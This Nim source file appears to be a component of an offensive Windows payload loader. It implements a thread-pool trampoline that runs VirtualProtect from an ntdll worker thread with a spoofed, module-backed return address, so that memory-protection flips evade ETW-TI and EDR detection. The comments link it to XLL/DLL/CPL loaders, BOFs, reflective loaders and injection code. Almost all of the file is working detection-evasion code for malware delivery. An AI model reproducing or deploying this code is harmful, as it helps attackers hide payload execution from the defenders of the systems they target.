## proxyload.nim — clean-stack proxied call for the loader (WINDOWS-ONLY).
##
## Routes a sensitive call through a thread-pool work item entered via an asm
## `jmp` (not `call`) trampoline, so the call runs on an ntdll!TppWorkerThread
## with no return frame pointing back into the caller. The clean-room Nim sibling
## of bof-src/proxyload (and the loader-side partner of the pool_direct technique
## in inject.nim). Driven by -d:proxyLoad.
##
## -d:proxyCallback:<module!func>  (E1) selects the proxied protect thunk. Default
##                                 kernel32!VirtualProtect — a 4-argument
##                                 (addr,size,newProt,&old) call that fits the
##                                 register-only trampoline safely and whose result
##                                 we verify out-of-band (the tail-`jmp` discards
##                                 the return value). kernelbase!VirtualProtect is a
##                                 drop-in alternative.
##
## HONESTY / scope. This loader is delivered as an ON-DISK PE (XLL/DLL/CPL), so its
## own .text is already image-backed — the ETW-TI "return address into unbacked RX"
## signal that this trampoline hides mainly bites BOFs / reflective loaders running
## from private RWX. In the loader its payoff is secondary: it composes with
## pool_direct to make the RX protection flip ALSO issue from a pool worker, for a
## fully thread-pool-native in-process path. The high-value, fully parametrizable
## proxied-call surface (arbitrary module!func, NtProtect/NtAlloc — Extensions E1/E2)
## lives in bof-src/proxyload. Compile-/export-verified on this darwin host, NOT
## detonated.

when not defined(windows):
  {.error: "proxyload is windows-only — build with --os:windows -d:mingw".}

const
  proxyCallback {.strdefine.} = "kernel32!VirtualProtect"

# The trampoline. ntdll enters it as a PTP_WORK_CALLBACK with a CALL:
#   rcx = instance, rdx = ctx (ProxyCtx*), r8 = work.
# [rsp] already holds an ntdll return address with valid shadow space above it, so
# tail-`jmp`ing to ctx->fn reuses that frame: fn runs with a module-backed return
# address and no caller frame of ours on the stack. Load the four register args
# from ctx BEFORE clobbering rdx (= ctx), which is loaded last.
{.emit: """
__asm__(
  ".text\n"
  ".globl sc_proxy_cb\n"
  "sc_proxy_cb:\n"
  "    movq 0x00(%rdx), %rax\n"   /* rax = fn                                 */
  "    movq 0x10(%rdx), %rcx\n"   /* a1 -> rcx                                */
  "    movq 0x20(%rdx), %r8\n"    /* a3 -> r8                                 */
  "    movq 0x28(%rdx), %r9\n"    /* a4 -> r9                                 */
  "    movq 0x18(%rdx), %rdx\n"   /* a2 -> rdx (LAST: clobbers ctx)           */
  "    jmpq *%rax\n"              /* tail-call: fn inherits ntdll return addr */
);
extern void sc_proxy_cb(void *inst, void *ctx, void *work);
""".}

proc sc_proxy_cb(inst, ctx, work: pointer) {.importc: "sc_proxy_cb", nodecl.}

type
  # Fixed asm offsets (see the trampoline) — plain value object, no hidden header.
  ProxyCtx = object
    fn: pointer     # 0x00: function the worker tail-jmps to
    count: uint64   # 0x08: unused padding (keeps a1 at the asm-expected 0x10)
    a1: uint64      # 0x10 -> rcx
    a2: uint64      # 0x18 -> rdx
    a3: uint64      # 0x20 -> r8
    a4: uint64      # 0x28 -> r9

proc GetModuleHandleA(name: cstring): pointer {.importc, stdcall, header: "<windows.h>".}
proc LoadLibraryA(name: cstring): pointer {.importc, stdcall, header: "<windows.h>".}
proc GetProcAddress(module: pointer, name: cstring): pointer
  {.importc, stdcall, header: "<windows.h>".}

# ntdll thread-pool work APIs (ntdll is always mapped; dynlib resolves via loader).
proc TpAllocWork(work: ptr pointer, cb, ctx, env: pointer): int32
  {.importc, stdcall, dynlib: "ntdll.dll".}
proc TpPostWork(work: pointer) {.importc, stdcall, dynlib: "ntdll.dll".}
proc TpWaitForWork(work: pointer, cancelPending: int32)
  {.importc, stdcall, dynlib: "ntdll.dll".}
proc TpReleaseWork(work: pointer) {.importc, stdcall, dynlib: "ntdll.dll".}

proc resolveCallback(spec: string): pointer =
  ## Resolve "module!func" → function pointer (nil on failure). The module is
  ## resolved if already present, else loaded by name (resolve-only; not the
  ## proxied call). Used for the E1 -d:proxyCallback override.
  let bang = spec.find('!')
  if bang <= 0 or bang >= spec.len - 1: return nil
  let modName = spec[0 ..< bang]
  let fnName  = spec[bang + 1 .. ^1]
  var m = GetModuleHandleA(cstring(modName))
  if m == nil: m = LoadLibraryA(cstring(modName))
  if m == nil: return nil
  GetProcAddress(m, cstring(fnName))

proc proxyInvoke(ctx: ptr ProxyCtx): bool =
  ## Run ctx->fn(a1..a4) on a thread-pool worker via the clean-stack trampoline.
  ## The target's return value is intentionally discarded (tail-jmp); callers
  ## verify success out-of-band.
  var work: pointer = nil
  if TpAllocWork(addr work, cast[pointer](sc_proxy_cb), ctx, nil) < 0 or work == nil:
    return false
  TpPostWork(work)
  TpWaitForWork(work, 0)
  TpReleaseWork(work)
  true

proc proxyProtect*(address: pointer, size: csize_t, newProt: uint32): bool =
  ## Flip page protection on `address` to `newProt` via the configured protect
  ## thunk (default kernel32!VirtualProtect) run on a thread-pool worker — the
  ## memory-protection change, the #1 ETW-TI trigger, then issues from a clean
  ## ntdll!TppWorkerThread stack. Returns false on any resolve/thread-pool failure
  ## (callers fall back to a direct flip). The old-protection output is written to
  ## a local throwaway (a4 = &old), so the 4-arg contract is complete and safe.
  let fn = resolveCallback(proxyCallback)
  if fn == nil: return false
  var old: culong = 0
  var ctx: ProxyCtx
  zeroMem(addr ctx, sizeof(ProxyCtx))
  ctx.fn = fn
  ctx.a1 = cast[uint64](address)
  ctx.a2 = uint64(size)
  ctx.a3 = uint64(newProt)
  ctx.a4 = cast[uint64](addr old)
  proxyInvoke(addr ctx)
